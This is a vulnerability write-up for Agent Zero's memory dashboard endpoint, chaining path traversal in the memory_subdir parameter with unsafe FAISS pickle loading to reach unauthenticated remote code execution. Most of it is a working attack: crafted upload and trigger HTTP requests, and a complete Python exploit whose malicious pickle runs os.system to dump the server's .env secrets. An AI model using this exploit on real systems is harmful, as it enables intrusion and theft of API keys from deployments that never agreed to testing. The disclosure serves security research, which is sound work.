# Agent Zero memory dashboard path traversal + FAISS pickle deserialization RCE

## Vulnerability Introduction

The `/api/plugins/_memory/memory_dashboard` endpoint of Agent Zero does not validate the `memory_subdir` parameter and concatenates it directly into the FAISS index directory path; moreover, when the hash file is missing, `_verify_index_hash()` returns `True`, so `MyFaiss.load_local(allow_dangerous_deserialization=True)` runs `pickle.load` on `index.pkl`. An attacker can upload a valid `index.faiss` and a malicious `index.pkl` to `usr/uploads`, then request `memory_subdir="../uploads"` to execute arbitrary code in the Agent Zero process (unauthenticated by default; pre-auth).

**CWE:** CWE-22, CWE-502 · **CVSS 3.1:** 9.8 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`, default no-login deployment) · **Affected version:** agent0ai/agent-zero @ a6e41ca5330a (main, 2026-11-20) · **Repository:** https://github.com/agent0ai/agent-zero

**Preconditions:** default deployment with no `AUTH_LOGIN` configured (Agent Zero's default); the attacker can reach the Web UI port (default `5000`; Docker exposes container port `80`, commonly mapped as e.g. `-p 127.0.0.1:5080:80`).

## vulnerability analysis

**Trigger point:** `plugins/_memory/api/memory_dashboard.py:147-157` — `_search_memories()` reads `input.get("memory_subdir", "default")` and calls `Memory.get_by_subdir(memory_subdir, preload_knowledge=False)` with no validation.

![plugins/_memory/api/memory_dashboard.py 147-157 — memory_subdir = input.get(...); Memory.get_by_subdir(memory_subdir, ...)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-mem-dashboard.png)

```python
async def _search_memories(self, input: dict) -> dict:
    ...
    memory_subdir = input.get("memory_subdir", "default")
    ...
    memory = await Memory.get_by_subdir(memory_subdir, preload_knowledge=False)
```

**Path join:** `plugins/_memory/helpers/memory.py:666-673` — `abs_db_dir(memory_subdir)` calls `files.get_abs_path("usr/memory", memory_subdir)` directly; `../uploads` → `usr/uploads`.

![plugins/_memory/helpers/memory.py 666-673 — abs_db_dir: files.get_abs_path("usr/memory", memory_subdir)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-mem-abs-db-dir.png)

```python
def abs_db_dir(memory_subdir: str) -> str:
    ...
    return files.get_abs_path("usr/memory", memory_subdir)
```

**Load point:** `plugins/_memory/helpers/memory.py:180-192` — if `index.faiss` exists under `db_dir`, after `_verify_index_hash(db_dir)` passes → `MyFaiss.load_local(..., allow_dangerous_deserialization=True)`.

![plugins/_memory/helpers/memory.py 180-192 — MyFaiss.load_local(..., allow_dangerous_deserialization=True)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-mem-load-local.png)

```python
if os.path.exists(db_dir) and files.exists(db_dir, "index.faiss"):
    if not Memory._verify_index_hash(db_dir):
        ...
    else:
        db = MyFaiss.load_local(
            folder_path=db_dir,
            embeddings=embedder,
            allow_dangerous_deserialization=True,
            ...
        )
```

**Hash check flaw:** `plugins/_memory/helpers/memory.py:568-575` — `_verify_index_hash()` returns `True` when `index.faiss.sha256` is absent, so an attacker simply does not upload the hash file.

![plugins/_memory/helpers/memory.py 568-575 — _verify_index_hash returns True when hash file is missing](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-mem-verify-hash.png)

```python
def _verify_index_hash(abs_dir: str) -> bool:
    faiss_path = os.path.join(abs_dir, "index.faiss")
    hash_path = os.path.join(abs_dir, "index.faiss.sha256")
    if not os.path.exists(hash_path):
        return True
```

**Pickle execution:** `MyFaiss.load_local` (`langchain_community.vectorstores.FAISS`) reads `index.faiss` and then runs `pickle.load(open("index.pkl", "rb"))` — the `__reduce__` of the malicious pickle executes arbitrary commands on deserialization.

**Payload drop point (upload):** `api/upload.py:12-40` — `UploadFile.allowed_file()` always returns `True` and writes uploads to `usr/uploads/<filename>` (no extension check); `requires_auth` passes directly when no login is configured (`helpers/api.py:175-183`), and the CSRF token comes from `/api/csrf_token`.

## Vulnerability reproduction

### data packet (craft index.faiss and malicious index.pkl)

```python
import os, pickle, faiss, numpy as np

# valid minimal FAISS index (load_local runs faiss.read_index(index.faiss) first)
idx = faiss.IndexFlatL2(8)
idx.add(np.zeros((1, 8), dtype="float32"))
faiss.write_index(idx, "index.faiss")

# malicious pickle: FAISS.load_local's pickle.load(f) triggers __reduce__
class P:
    def __reduce__(self):
        return (os.system, (r"cmd /c type usr\.env > tmp\azpoc_memory_out.txt",))

pkl_bytes = pickle.dumps((P(), {}), protocol=4)
```

### data packet (upload index.faiss / index.pkl to usr/uploads)

```http
POST /api/upload HTTP/1.1
Host: 127.0.0.1:5000
Origin: http://127.0.0.1:5000
Referer: http://127.0.0.1:5000/
Cookie: session=<flask-session>
X-CSRF-Token: <csrf-token>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="index.faiss"
Content-Type: application/octet-stream

<binary — faiss.IndexFlatL2(8) index bytes>

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="index.pkl"
Content-Type: application/octet-stream

<binary — pickle.dumps((P(), {})) bytes>

------WebKitFormBoundary--
```

Response (Windows local dev): HTTP 500 `PermissionError: [Errno 13] Permission denied: '...\usr\uploads'` — `write_stream_atomic` raises after the file is written, when it does `os.open(dir)+fsync` (Windows cannot open a directory); **the files are written** to `usr/uploads/index.faiss` and `usr/uploads/index.pkl` (a multi-file request aborts on the first exception, so the two files were uploaded in separate requests); on Linux/Docker it returns HTTP 200 `{"filenames":[...],"files":[...]}`.

![upload data packet — POST /api/upload uploads index.faiss + index.pkl to usr/uploads](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-mem-p1-upload.png)

### data packet (trigger memory_dashboard with memory_subdir path traversal)

```http
POST /api/plugins/_memory/memory_dashboard HTTP/1.1
Host: 127.0.0.1:5000
Origin: http://127.0.0.1:5000
Referer: http://127.0.0.1:5000/
Cookie: session=<flask-session>
X-CSRF-Token: <csrf-token>
Content-Type: application/json

{"action":"search","memory_subdir":"../uploads"}
```

Response HTTP 200:

```json
{"success": false, "error": "'int' object has no attribute '_dict'", "memories": [], "total_count": 0}
```

(the `error` comes from the malicious pickle returning an `int` as docstore, then FAISS construction fails — `pickle.load` has already executed.)

Server-side execution chain:

```
memory_dashboard._search_memories
  memory_subdir = "../uploads"
  → Memory.get_by_subdir("../uploads")
  → abs_db_dir(): usr/memory/../uploads = usr/uploads
  → _verify_index_hash(usr/uploads): no index.faiss.sha256 → True
  → MyFaiss.load_local(..., allow_dangerous_deserialization=True)
  → faiss.read_index(index.faiss) → pickle.load(index.pkl) → __reduce__ → os.system(...)
```

![memory_dashboard data packet — memory_subdir "../uploads" → 200 (pickle executed, int docstore error)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-mem-p2-dashboard.png)

### Result (RCE command reads usr/.env)

`tmp/azpoc_memory_out.txt`:

```
A0_PERSISTENT_RUNTIME_ID=220b5fb5d8e522a7692ab50fd6ef1f8b

DEFAULT_USER_UTC_OFFSET_MINUTES=480
API_KEY_OTHER=sk-****
AZ_POC_SECRET=HELLO_FROM_DOTENV_20261219

DEFAULT_USER_TIMEZONE=Asia/Shanghai
```

### PoC script

Complete exploit (`pip install requests faiss-cpu numpy`):

```python
import os
import pickle
import faiss
import numpy as np
import requests

BASE = "http://127.0.0.1:5000"

# 1) minimal valid FAISS index + malicious pickle
idx = faiss.IndexFlatL2(8)
idx.add(np.zeros((1, 8), dtype="float32"))
faiss.write_index(idx, "index.faiss")
faiss_bytes = open("index.faiss", "rb").read()

class P:
    def __reduce__(self):
        return (os.system, (r"cmd /c type usr\.env > tmp\azpoc_memory_out.txt",))

pkl_bytes = pickle.dumps((P(), {}), protocol=4)

s = requests.Session()
s.headers.update({"Origin": BASE, "Referer": BASE + "/"})
tok = s.get(BASE + "/api/csrf_token").json()["token"]

# 2) upload both files to usr/uploads (no extension check)
for name, data in (("index.faiss", faiss_bytes), ("index.pkl", pkl_bytes)):
    r = s.post(BASE + "/api/upload", headers={"X-CSRF-Token": tok},
               files={"file": (name, data, "application/octet-stream")})
    print("upload", name, r.status_code)

# 3) memory_subdir path traversal -> abs_db_dir("usr/memory/../uploads") -> load_local -> pickle.load(index.pkl)
r = s.post(BASE + "/api/plugins/_memory/memory_dashboard",
           headers={"X-CSRF-Token": tok, "Content-Type": "application/json"},
           json={"action": "search", "memory_subdir": "../uploads"})
print("dashboard:", r.status_code, r.text[:120])
# Result: <agent-zero base>/tmp/azpoc_memory_out.txt contains the output of `cmd /c type usr\.env`
```
